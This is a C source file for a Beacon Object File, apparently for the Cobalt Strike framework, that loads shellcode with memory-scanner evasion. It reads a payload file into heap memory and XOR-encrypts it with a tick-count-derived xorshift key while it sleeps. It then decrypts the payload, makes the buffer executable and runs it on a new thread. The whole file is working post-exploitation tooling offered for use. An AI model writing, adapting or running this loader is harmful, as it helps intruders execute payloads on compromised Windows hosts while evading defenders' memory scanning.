/*
 * bof-heap-encrypt <shellcode-file> [delay-seconds]
 *
 * Demonstrate encrypted heap staging: read the payload into a heap buffer,
 * XOR it with an ephemeral xorshift stream, sleep for the requested number of
 * seconds (default 5) so the encrypted bytes are what a memory scanner sees
 * while dormant, then decrypt in place, make the buffer executable and run
 * it on a new thread.
 *
 * The key is derived from the tick count and the buffer address and is not
 * printed.  This is not a full "encrypted beacon" implementation; it shows
 * the staging pattern and is still subject to behavioural detection.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static unsigned long long next_rand(unsigned long long *s)
{
    unsigned long long x = *s;
    x ^= x >> 12;
    x ^= x << 25;
    x ^= x >> 27;
    *s = x;
    return x * 0x2545F4914F6CDD1DULL;
}

static void xor_stream(unsigned char *buf, unsigned int len, unsigned long long *st)
{
    unsigned int i;
    unsigned long long word = 0;
    int have = 0;

    for (i = 0; i < len; i++) {
        if (!have) {
            word = next_rand(st);
            have = 8;
        }
        buf[i] ^= (unsigned char)(word & 0xff);
        word >>= 8;
        have--;
    }
}

void go(char *args, int alen)
{
    datap parser;
    char *path, *delayarg = "5";
    int plen = 0, dlen = 0;
    unsigned char *data = NULL;
    unsigned int size = 0;
    unsigned long long state;
    DWORD old = 0, tid = 0;
    HANDLE th;
    int delay;

    BeaconDataParse(&parser, args, alen);
    path = BeaconDataExtract(&parser, &plen);
    delayarg = BeaconDataExtract(&parser, &dlen);
    if (!path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: heap-encrypt <shellcode-file> [delay-seconds]\n");
        return;
    }
    delay = (delayarg && delayarg[0]) ? bof_atoi(delayarg) : 5;
    if (delay < 0) delay = 0;
    if (delay > 3600) delay = 3600;

    if (bof_read_file(path, &data, &size) != 0) {
        bof_error_text("shellcode", "cannot read the payload file");
        return;
    }
    if (size < 16) {
        BeaconPrintf(CALLBACK_ERROR, "payload is too small (%u bytes)\n", size);
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    state = (unsigned long long)KERNEL32$GetTickCount64() ^
            (unsigned long long)(ULONG_PTR)data ^
            0x9E3779B97F4A7C15ULL;
    if (!state) state = 1;

    BeaconPrintf(CALLBACK_OUTPUT, "================ encrypted heap staging ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] %u byte(s) staged at %p\n", size, data);

    xor_stream(data, size, &state);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] buffer encrypted; sleeping %d second(s)\n", delay);
    KERNEL32$Sleep((DWORD)delay * 1000);

    xor_stream(data, size, &state);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] buffer decrypted\n");

    if (!KERNEL32$VirtualProtect(data, size, PAGE_EXECUTE_READ, &old)) {
        bof_error_win32("VirtualProtect", KERNEL32$GetLastError(),
                        "cannot make the decrypted buffer executable");
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }
    KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(), data, size);

    th = KERNEL32$CreateThread(NULL, 0,
                               (LPTHREAD_START_ROUTINE)data, NULL, 0, &tid);
    if (!th) {
        bof_error_win32("CreateThread", KERNEL32$GetLastError(),
                        "cannot run the decrypted payload");
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] payload thread %lu started\n",
                 (unsigned long)tid);
    KERNEL32$WaitForSingleObject(th, 5000);
    KERNEL32$CloseHandle(th);

    /* Do not free while the thread may still be executing. */
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] encrypted-at-rest staging is complete; the buffer stays "
                 "allocated for the life of the process\n");
}
